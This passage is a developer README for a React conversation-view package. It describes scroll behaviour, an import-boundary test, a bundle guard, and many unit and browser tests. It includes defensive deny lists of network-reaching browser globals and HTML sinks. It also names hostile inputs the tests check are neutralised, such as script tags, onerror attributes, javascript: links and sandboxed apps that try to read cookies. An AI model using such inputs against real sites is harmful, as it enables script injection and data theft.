  not follow it either (`jumpedTo`). A press on the rail ends what brings an
  opened row into sight (`reveal.ts` listens on the frame that holds both).
  What the view shows stays put when entries above it come or go, as a turn
  that ends folds its steps (`timeline/stay.ts`), unless the view follows the
  end. For that one update the virtualizer's own correction for rows measured
  as they are drawn is off, and the place is kept from the entries as measured:
  a view that stood still for 150 ms has its new rows measured as they are
  drawn, and the virtualizer would write its correction over the old position,
  which a list that got shorter cuts off.
- The virtualizer's functions change with every measure, so the React
  Compiler would skip the component (`react/incompatible-library`, disabled
  there with that reason).

## The rule

`src/boundary.test.ts` enforces it from the syntax tree:

- among packages, a source file imports only `@consola/conversation` (any
  entry), `@consola/conversation-client`'s entries but those that reach a host
  (`REFUSED_CLIENT_ENTRIES`: `connection`, `authorization`, `rpc`), and of the
  rest only by `import type` those whose files load the socket client
  (`SOCKET_CODE`, walked through the client's value imports: `state/thread`,
  `state/conversation`, `state/mcp-apps` and `operations` today, so a composer or an app's frame
  cannot pull the socket client into cloud-web's `ui` by a value import),
  `@consola/harness-core`'s contract side (root, `client`, `modelShortName`,
  `shared/…`), each harness's `client` and `settings`, and the view libraries
  (`VIEW_LIBRARIES`: React, Radix Themes, the Markdown pipeline, the
  virtualizer, Shiki's tokenizer, engine and grammars, `hast`'s types). So no `orchestration`, host, runner,
  `harness-*` server or test code, no `node:` builtin, no SDK, no `effect`
  module (the composer needs none: it runs no effect, the app's runner does);
- it names no global that reaches the network, storage or another page
  (`MACHINE_GLOBALS`: `fetch`, `WebSocket`, `Image`, `FontFace`, `navigator`,
  `window`, `document`, `location`, `history`, `parent`, `top`, `opener`,
  storage, `postMessage`…; a local named like one reads as it, so
  name it otherwise), but for the clipboard, which `copy/useCopy.ts` alone
  writes to and nothing reads; it never sets HTML from a string (`HTML_SINKS`), and gives
  every element with a `target` `rel="noopener noreferrer"`;
- what each entry point reaches holds no test code (`*.test.*`, `testing/`);
- `package.json` is AGPL and depends on the wire, the client, harness-core and
  the view libraries alone, with React, React DOM and Radix Themes as peers.

**The bundle.** `build/browserGuard.ts` checks what the boundary test cannot
see, every module a browser bundle of the view reaches, other packages'
included. It asks first the rule every browser build of Consola's runs
(`tools/closed-source-sdks.mjs`, `browserImportRefusal` and
`browserFileRefusal`: no closed-source agent SDK, no harness's Node side,
nothing that runs the harnesses), then refuses what the view alone may not
reach (a Node builtin, the runner and the sandbox, `conversation-client`'s
way to a host).
`build/browserGuard.test.ts` builds `src/index.ts` as an embedder's bundler
would (React, React DOM and Radix Themes left to the page) through the guard,
and checks the output names no closed-source SDK; fixtures show the guard
fails a build on a Node builtin, a harness's Node side (by its name or by its
path), `harness-testing`, `conversation-client`'s connection or the host,
naming the importing file, and on a value import of `state/thread`,
`state/mcp-apps` or `operations`, whose files reach the client's socket
folders (refused by path), while an `import type` of each, erased before
bundling, builds.

## Tests

```bash
pnpm --filter @consola/conversation-ui test        # unit (Node) and browser (Chromium)
pnpm --filter @consola/conversation-ui typecheck   # effect-tsgo, the browser's program and Node's
pnpm --filter @consola/conversation-ui exec playwright install chromium   # once
pnpm --filter @consola/conversation-ui dev         # the dev page, http://localhost:5177 (the work log's: /log.html, subagents': /subagents.html, loading: /?view=loading)
```

- **Unit** (`*.test.ts`, Node): the boundary, the bundle guard, the image
  policy (origins, addresses not written out in full, only a simple `srcset`,
  with parenthesis tricks, commas in URLs and odd spaces refused, attachment
  previews), a link's host, the checkout strip's words and choices
  (`composer/checkout.test.ts`: a strip before the first message alone, the
  choices in order, the previous worktree
  only when there is one, the choice shown, what a read-only strip says, the
  base search, what a first message carries for each choice and when it is
  refused, the same place told from another), a worktree setup's facts
  (`composer/worktreeSetup.test.ts`: a failure read from the thread only for
  the latest run, before it started, with the host's failure item, none once
  retried or run past; which card shows, its heading, what a screen reader is
  told, a stage's words), the usage limit's words (`composer/usageLimit.test.ts`:
  how long until a reset, when it is in the page's words, the line once a
  choice is on, what a screen reader is told, when the countdown reads again),
  the rows, the list's entries (`timeline/entries.test.ts`: what joins a group
  and what never does, the live line, keys that stay put, folds, steers,
  superseded attempts, what each visibility draws, images, and the shape the
  position markers read), an edit's lines (`log/diff.test.ts`), subagents
  (`subagents/subagents.test.ts`: statuses and their words, times, a group's
  counts and order, a row's line, a model's name, and a thread with no runs read
  as turns), the composer's
  facts (a running turn,
  the queue by its runs and in their order, without what is not the person's,
  requests once each, dropped once answered, and how a request the
  provider cannot take live is answered, a recovered question included), and
  when a draft's message is on its way (from its send until it is taken or
  refused, not again as the person retypes it), and the model picker's logic
  (`modelPicker/models.test.ts`: a model's thinking levels, under the ids
  `conversation-client` reads as reasoning, its speed and Ultracode (Claude's
  Fast mode and Ultracode, off by default, as the selection chose them, a
  legacy Ultracode level, a service tier's choices with their bolts and words,
  none for a model without them), a pick that keeps the level and Fast mode
  where the new model offers them, the list without older models, the search, the
  favourites read back defensively, the shortcut's key), and the words of the
  speed switcher and the Ultracode row (`modelPicker/modes.test.ts`: the
  switcher's heading and its chip's name, never Ultracode's, Claude's words
  and pages, Codex's harness's own words first (its Fast and Ultrafast each
  with "more usage"), else its page's, at their sections, and no page for its Flex, a Pi
  provider's own words alone with none of Codex's for the same ids, nothing a
  record's prototype answers, and every page on its CLI's docs host over
  https).
- **Browser** (`*.browser.test.tsx`, Vitest's browser mode with Playwright's
  Chromium, inside Radix Themes, `testing/render.tsx`): every kind's fixture
  draws, an unknown kind is a plain row, an app without an app host is a plain
  tool row; hostile HTML
  (a `<script>`, an `onerror`, a `style`, an `<iframe>`, a form, a
  `javascript:` link, an embed) draws harmless and the allowlist's elements
  draw; links open apart and name the host they go to, a `#…`, relative or
  half-written link is text, and a footnote jumps to its note and back inside
  the item with the address unchanged; a refused image inside a link is text;
  a click on a web link goes to the app's `onOpenLink` (`links/linkClick.browser.test.tsx`:
  a plain click with the address and no keys, the page's own opening stopped
  when it answers true and left to the link when false, read from
  `defaultPrevented` after the view's handler; ⌘ said; never for an email;
  the same for a refused image's link, a search result's `ExternalLink` and
  through the timeline; and without it, nothing stopped and the same markup);
  a web link's menu (`links/linkMenu.browser.test.tsx`): a right-click shows
  its three items in t3's order, and only the last two without `openInApp`;
  each item calls its own with the address once, closes the menu and gives the
  keyboard back to the link; Copy Link copies the address as the link holds it
  and says so politely, or that it could not; Shift+F10 and the menu key open
  it from the link's lower left corner with the keyboard on its first item,
  Enter chooses and Escape gives the keyboard back, and no other key opens it;
  a folded message under it stays folded as the keyboard moves through its
  items; none on an email, nor without `linkMenu` (the same markup); a refused
  image's link, `ExternalLink` and the timeline carry it; it stands on the app's
  overlay layer; both appearances read;
  an image on another origin, or one not written out in full, is never
  requested (Playwright's record of every request the page makes,
  `watchRequests`), from Markdown, raw `<img>`, `<picture>` or a `srcset`
  (one whose parentheses hide a refused image from a depth count included),
  while allowed ones load from a loopback image server the config starts
  (`imageServerPort`); 2,000 rows draw a few dozen, and the list follows the
  end, through a resize too, and through a scroll event read after the view
  got shorter and before it kept the end; it is a list with a live region that summarises
  new items, and the keyboard lands on it from "Jump to the latest"; both
  appearances read; and a replayed fixture's conversation is drawn from a host.
  MCP apps (`apps/McpAppFrame.browser.test.tsx`), served by the tests' server
  of app documents (`testing/appDocuments.ts`, on loopback, answered with
  `mcpAppDocumentResponse`; a test registers its app with it first, through
  the config's `appDocument` command, and the server serves it at an address
  it chose, `/doc/<id>`, so nothing of a request's address becomes a
  document) over a runner that records each command, each app
  written to try something (`testing/apps.ts`): it reads none of the page's
  cookies, storage or DOM, its origin is opaque, its fetch, popup and page
  navigation go nowhere; another frame and the page posting as it (its own port
  offered as a document's) run nothing; a tool it may not call is refused
  unasked; a write asks with its arguments, runs only on yes, and a second
  question while one waits is refused; a press it timed to its request, begun
  before the question was armed, never answers it, and the frame does not move
  when the question opens, nor resize while it is open (the height the app
  asked for comes once it is answered); a message is sent as the app's and
  drawn as the app's; a question sooner than the cool-down is refused; a link
  it asks to open after the person clicked its button goes to `openLink` with
  no question, while the page holds the click's activation, and one asked with
  no click, or once the person clicked away from the app, is refused with
  "Links open only from a click in the app.", an `openLink` that throws refuses
  it in its words, and with no `openLink` it cannot be opened; a
  message over the bridge's cap is refused; an app that leaves its page is
  stopped, after a second load, as it leaves (its document and the next both
  holding their loads open, so only its notice can stop it), and with no
  notice (the server leaves it out of an app registered with
  `leaveNotice: 'off'`) once the next document has loaded and the first does
  not answer, while an app that stays is kept past that check; and no
  address, the page's own origin or a `data:` document is a plain row. A
  replayed app (`apps/McpAppReplay.browser.test.tsx`): Claude's tool with a
  `ui://` document is captured, saved, served from where it was saved, drawn,
  and its read-only call goes through the host to its own server and back, a
  tool hidden from it refused.
  The sandbox link card (`links/SandboxLinkCard.browser.test.tsx`): drawn for
  Claude's and Codex's names of the tool from the facts alone, nothing of the
  row's output; a hostile address (`javascript:`, markup) is text, and Open is
  only `openHref`'s, apart, and none for a `javascript:`, `data:`, relative or
  credentialed address; Share asks first, is not answered by a press before it
  is armed, and calls `setScope` once; Cancel calls nothing and gives the
  keyboard back; Only me narrows without asking; a refusal is said and one
  press at a time; no choice for someone who may not make it; an ended link,
  a link still read or waited for and none made; a failed call, the tool
  without `sandboxLinks`, another tool and a port no link takes are plain
  rows; and the timeline carries `sandboxLinks` to the row.
  The work log (`log/WorkLog.browser.test.tsx`): folds and groups opened with
  Enter and Space and named for a screen reader, labels whole in the page and
  cut on the line, the time on hover and focus, a group's box and its following,
  rows open after scrolling and a remount, a group of 2,000 rows drawn near its
  box alone, a row opened below the view brought into sight and no other, a turn
  that ends around an open row; Try again, faded edges, words that stand out;
  nothing read while closed, every state of an opened row, output in its colours
  and as text in both appearances, an edit's change and Open in Changes, a tool,
  a thought, a subagent, an answered question; the shimmer, a timer that draws
  nothing else again, no element replaced while a turn streams; images from the
  view's own `blob:` URLs, released; announcements, and a 360px pane.
  Subagents (`subagents/Subagents.browser.test.tsx`): a row's words, columns and
  ticking time; every status in words; the line changing in place and at a pace;
  the ring travelling only at work, closing once as it is seen to finish and
  never on a mount, and nothing moving with less motion (the config's
  `reduceMotion` command); opening a thread or in place; the hover card; a group,
  its counts, its columns and its box; coming back to the same scroll position
  with the row lit and the keyboard on it, also in a timeline never drawn, a
  closed group and a thread where the row is gone; a subagent's view loading, at
  work, done, refused, nested and at 360px, its task its own or handed in, its
  answer waited for; hostile titles and words as text.
  The position rail over the work log (`timeline/PositionRail.browser.test.tsx`):
  a jump lands on its message with the turns above folded, open and never
  measured, or hidden by the person's setting; it stays there through new
  steps, short of the end too, and as a turn ends and folds above it once the
  view has stood still (a list that ends short of where it stood, and one that
  runs past it); an opened
  row and a jump do not fight; the running bar between steps, after a steer and
  in a stored record; and the rail clear of the rows from 360 to 1400px.
  A failed turn in the work log (`timeline/FailedTurn.browser.test.tsx`): its
  steps one by one and its failure a row with its moves, whatever the setting;
  an older one, with one quiet line; and the strip in place of its rows.
  The composer, over a runner that records each command
  (`testing/composer.ts`): Enter sends the text as typed, Shift+Enter breaks
  the line, an input method's Enter and empty text send nothing, nor does a
  thread not yet loaded or refused; a message queues while a turn runs, the
  queue shows, and Stop interrupts with the projection; a refusal shows the
  host's words and an unchanged resend sends the same ids, an edit new ones;
  a message over the length limit is refused before it is sent; a draft the
  app holds survives a remount mid-send, keeps its reason, resends by the same
  ids and empties once a send that settled while the view was gone is taken;
  while a turn runs Stop shows alone until there is something to queue (text,
  or a file alone), then Queue beside it, and the keyboard on Queue goes to
  the box when Queue goes; the app's controls sit in the card's bottom row,
  before Send and Stop; the keys are the box's description, clipped to
  nothing; a held queue says its messages run now or with the next one; Run
  now lets a held queue go (no run named), says the host's words when it refuses, and
  gives the keyboard to the message box once the queue runs; Remove takes a
  message out by its run, while a turn runs or once a stop held the queue, and
  sends nothing more once the host took it, and a message the host queued
  itself has none, one
  press at a time, with the host's words under the message it would not
  remove, and gives the keyboard to the message box once the message goes (the
  last one, and the queue with it, too); approvals (Approve and
  Decline, the rest under More, t3's answers and the provider's, with
  warnings) and questions (a choice, or the person's words) are answered in
  place, those the provider no longer waits on too (a refusal only, for an
  approval; an asynchronous question and a recovered one), and a request that
  cannot be answered says why; it takes the keyboard on mount only when asked,
  keeps it on a pressed answer, and gets it back when Stop or an answered
  request goes; an ended or stored conversation shows only the line; both
  appearances read; and under a timeline in a wide pane its card is
  twice `--space-8` wider than the timeline's items, both centred, and as wide in a
  narrow one.
  The usage-limit strip (`composer/UsageLimitBanner.browser.test.tsx`): on
  the card like a tab (its bottom on the card's top edge, inset, its top
  corners round), after its entrance; the title, when it resets as a `<time>`
  and how long until then, hidden from a screen reader; announced once,
  politely, through a status region there before it, without the countdown,
  and taking no keyboard; a choice pressed once at a time, `aria-disabled`
  while the app has it, its words changed with the keyboard still on it; a
  snooze and a wake through the app; a refusal in the app's words; no choice
  with no reset time or once it has come; the countdown reading "any moment
  now" in the last minute; the keyboard to the box when the strip goes with
  it; none without a limit or once ended; a tint in both appearances, each
  drawn alone (the page's `color-scheme` is its root theme's), a warm grey
  with no yellow over a light page as the eye sees it, the dark page's very
  `--amber-a2` and `--amber-a4`, the gauge amber in both.
  The checkout strip (`composer/CheckoutStrip.browser.test.tsx`): none
  without `checkout`; under the box, naming the choice and the branch, taking
  no keyboard; the choices in a menu, a pick handed to the app and the
  keyboard back on the chip; one choice said with nothing to press; the
  previous worktree by its folder and branch; a new worktree's base picker
  (the search keeping the keyboard, opening on the base chosen, Up, Down, a
  search and Enter, a press) and "No branch matches."; the origin switch only
  with a remote, its words toggling it; the first message carrying the
  worktree and the second not, the current checkout nothing and the previous
  worktree its path; a worktree with no base refused in words before anything
  is sent; a refused first message sent with another choice a new message;
  no strip once the thread has a run, whatever the app hands in; read only, a
  worktree the folder already is named by its folder and branch, said whole,
  and the current checkout; before the app has read where it may work, no first
  message sent and the words said, then sent with the worktree once it has,
  and Try again once the read failed; both appearances.
  The worktree setup card (`composer/WorktreeSetupCard.browser.test.tsx`):
  the stages with their states and details, the branch and the base, Cancel
  and Work in the current checkout, wholly above the box after its entrance,
  its last stage inside its own outline, in both appearances; no keyboard taken, announced politely; one move at a time, a
  second press while the host has it sending nothing; a refusal in the host's
  words; a failure read from the thread with no snapshot, its words, Retry and
  the current checkout; a cancel headed as one; the keyboard to the box when
  Retry goes with it, and when the card goes; none once finished or without a
  setup; both appearances.
  The menus (`composer/menus.browser.test.tsx`): the placeholder names the
  menus that open in t3's words, `@` only with a file search, none without
  `menus`, the queue's words first while a turn runs; `/` lists t3's own commands,
  the harness's and skills, narrows, moves with the arrows, picks with Enter,
  lists skills alone past a message's start, closes with Escape until another
  word, opens for no path; t3's words while scanned and with none; `$` lists
  skills with their badges, Tab picks the first and its chip is drawn; money
  opens nothing; `@` searches as the word changes and a click writes the link,
  the keyboard after it; `/model` opens the picker in the row; `/clear` arms,
  undoes, arms when sent alone and the next message carries `freshContext`;
  `/clear` offered only once there are messages; a sent message's chips.
  The model picker (`modelPicker/ModelPicker.browser.test.tsx`, at a desktop's
  width): the chip names the model and its level, and none for a model with
  none or left to its default; the panel opens above it with the search box
  holding the keyboard, lists only the provider given (the rail its star and
  that provider), filters as the person types, moves with Up and Down and picks
  with Enter, and picks with ⌘ and a digit without the key reaching the page's
  `window`, the keyboard then on the new model's level, or back on the chip for
  a model with none; thinking levels show only for a model that offers them,
  and a level picked changes the selection and closes the panel; Ultracode
  sits in their column after the divider, a switch named and described, with
  its words and Claude Code's page opening apart, the words and their link on
  two lines at the column's own width, never widened, only for a model that
  offers it, and alone (under the model's name, no heading) for a model with
  no levels; a press, or one on its name, turns it on with the level kept,
  the picker open and the keyboard on the switch, the model's chip saying it,
  and Space turns it off (as `false`); Tab reaches it from the levels, whose
  arrows stay among them, then its link; it works with a level and with Fast,
  each its own option; the speed chip sits in the foot, left of the access
  mode, naming the speed ("Speed: Standard"), with no inline control left
  there and never Ultracode's glyph; its panel opens above it, in a portal
  carrying the root class, with its heading, "Speed", naming the speeds (a
  radio group, each named and described), the chosen speed's words and page,
  and when a change applies, and no Ultracode; the keyboard lands on the
  chosen speed, the arrows show a speed's words without changing it and with
  the panel's height kept, and Enter sets it and closes the panel, the
  keyboard back on its chip and the picker still open, both chips following;
  a press sets Fast or Standard (as `false`) and closes it the same way, and a
  press on the chosen speed closes it with nothing changed; a thread that
  runs fast with Ultracode shows its speed there and its Ultracode on the
  model's chip alone; Escape gives the keyboard back to its chip with the
  picker still open and nothing changed, and a press outside closes it; Learn
  more opens apart at the shown speed's page, its address its title, the only
  link visible, and keeps its speed's words when the keyboard comes from that
  speed or the pointer from another; Codex's tiers (its own words first, else
  its page's, at their sections) and a Pi provider's (its own words, no
  page); no chip for a model that offers Ultracode and no speed, nor for one
  that offers neither, and the chip coming and going as a model is picked;
  the chip inside the foot in a narrow panel, and no foot where the model
  offers no speed; and a message sent from
  a composer the picker sits in carries the speed and Ultracode with the
  level; the access mode is beside the closed picker's chip and never in its
  panel, said with no button, or the permissions switcher
  where the app can change it, of every mode a provider that lists none
  offers or of the modes its provider lists;
  a star calls back with the favourites and fills the Favourites tab; Escape
  gives the keyboard back to the chip, and, in a composer's row where `/model`
  opened it, Escape or a pick gives it back to the box with the caret where it
  was; both appearances read, the Ultracode row's too (its name, its muted
  words, its link and the divider) and the speed switcher's (its words, its
  link and its filled speed); and an agent run's label says the model and
  where it is set, with nothing to press.
  Attachments (`attachments/AttachmentStrip.browser.test.tsx`): an image in
  the composer's draft is a thumbnail with no text, named by its buttons and
  its alt text, from a `blob:` URL, and a file a tile with its name and size;
  × removes one and gives the keyboard to the box; the magnifier shows on
  hover; pressing a thumbnail opens the lightbox with its image and the
  caption "<name> (i/n)", the keyboard on Close; the arrows and ← and → move
  (round from the first to the last), and no key reaches the page's
  `window`; Escape and Close close it and give the keyboard to the thumbnail
  of the image shown last; one image has no arrows and its name alone, and a
  press on the scrim closes it; the lightbox sits in a layer at the page's
  root whose `z-index` follows `--cui-overlay-layer`; a sent message's images
  are thumbnails with no × that open the lightbox over that message's images;
  a preview the policy refuses (another origin, an SVG `data:` URL) is never
  drawn or requested, the image a tile with its name; both appearances read.
  The drop area (`composer/dropArea.browser.test.tsx`): files dragged over the
  timeline draw the outline and the pill, `dragover` is cancelled with
  `copy`, and a drop there attaches them; moving across rows and into the box
  does not end it, and a leave for an element outside does; leaving the
  window, a `dragend` in the page and no `dragover` for `DRAG_GONE_MS` end it
  too; a text drag is left alone; a file too large is refused under the box;
  where the composer takes no files (attachments not allowed, an ended
  conversation) nothing shows yet the drag is cancelled with `none`; a
  composer alone takes a drop on its card with the pill; both appearances
  read.
  The permissions switcher (`modelPicker/PermissionsControl.browser.test.tsx`):
  said, not offered, without a change; a chip naming the mode, with a chevron,
  named for a screen reader; the panel above it with its heading, a segment per
  mode offered, each named and described, equal in width, the thread's filled,
  the mode's words and when a change applies; a press calls back once, the
  panel closes once the host took it, the keyboard on the chip, which names the
  new mode; one change at a time, none for the mode the thread is in; a refusal
  in the host's words, the panel staying; the keyboard lands on the thread's
  mode, the arrows show a mode's words without changing it (each key waits for
  its move: Radix's roving focus moves the keyboard a task after the key, and
  Chromium runs input before timers, so a second key sent at once can reach
  the segment the first is leaving and move from there again), a ring on the
  segment it is on, Enter changes it, Escape closes; a mode the harness does
  not offer fills no segment and says how it runs; both appearances read.
- **The hosts.** The browser project's global setup (`testing/hostSession.ts`)
  starts two of `@consola/host`'s replay sessions (`consola-host session
  --dev`, t3's recorded Claude `simple` fixture) on a machine of their own, as
  the host's tests do. It sends the first one the fixture's message
  (`testing/sendFixtureMessage.ts`, through the host's raw client,
  `testing/hostClient.ts`), and reads the message's text and model for
  the second (`--describe`), since the replay plays only the recorded message.
  `host.browser.test.tsx` reaches both from the page with `conversation-client`
  over the page's own `WebSocket` and `fetch`, as an app's services would: the
  timeline draws the first one's message and answer; on the second, opened with
  `openLiveConversation`, the test types the fixture's message into the
  composer and presses Enter, the composer's command runs through the
  conversation's `command` with `composerCommand`, and the timeline draws the
  turn through to the answer, after which only Send is left. A third replays
  an MCP app (`@consola/host`'s `testing/mcpAppReplay.ts`: t3's
  `claude_mcp_tool_presentation` fixture, the stand-in server `replayApp.ts`'
  `REPLAY_APP`, in Node's program only, written to the file `CONSOLA_TEST_MCP_APP` names, its state
  folder the setup's, `CONSOLA_TEST_STATE_DIR`), whose fixture's message
  `McpAppReplay.browser.test.tsx` has sent as it starts (the config's
  `sendAppMessage` command, `testing/appMessage.ts`), never the setup: the host
  lets Claude's session go two minutes after its turn ends, and the app's call
  needs it, so a message sent with the setup fails a suite that runs long; the
  tests' server of app documents serves what it saved there.
  The typecheck and the setup read the host's test modules, and through them
  `@consola/runner-protocol`'s build, which Turborepo builds first.
- **Motion.** Chromium is launched as a machine that asks for less motion
  (`--force-prefers-reduced-motion`), as the release's macOS runner is, and
  Playwright's page emulates `no-preference` over it. A test asks for less
  motion, and back, only with the config's `reduceMotion` command (Playwright's
  `emulateMedia`), never by clearing CDP's emulated media, which drops
  Playwright's emulation and leaves every later test with no motion.
- The browser project prebundles every dependency the page loads in one pass
  (`optimizeDeps.include`): one found later is optimised on its own, with a
  React of its own, and its hooks fail.

CI checks the package in the per-package matrix
(`.github/scripts/ci-scope.mjs`), which installs Chromium first through the
package's `setup:browser` script, and `pnpm test` runs it.
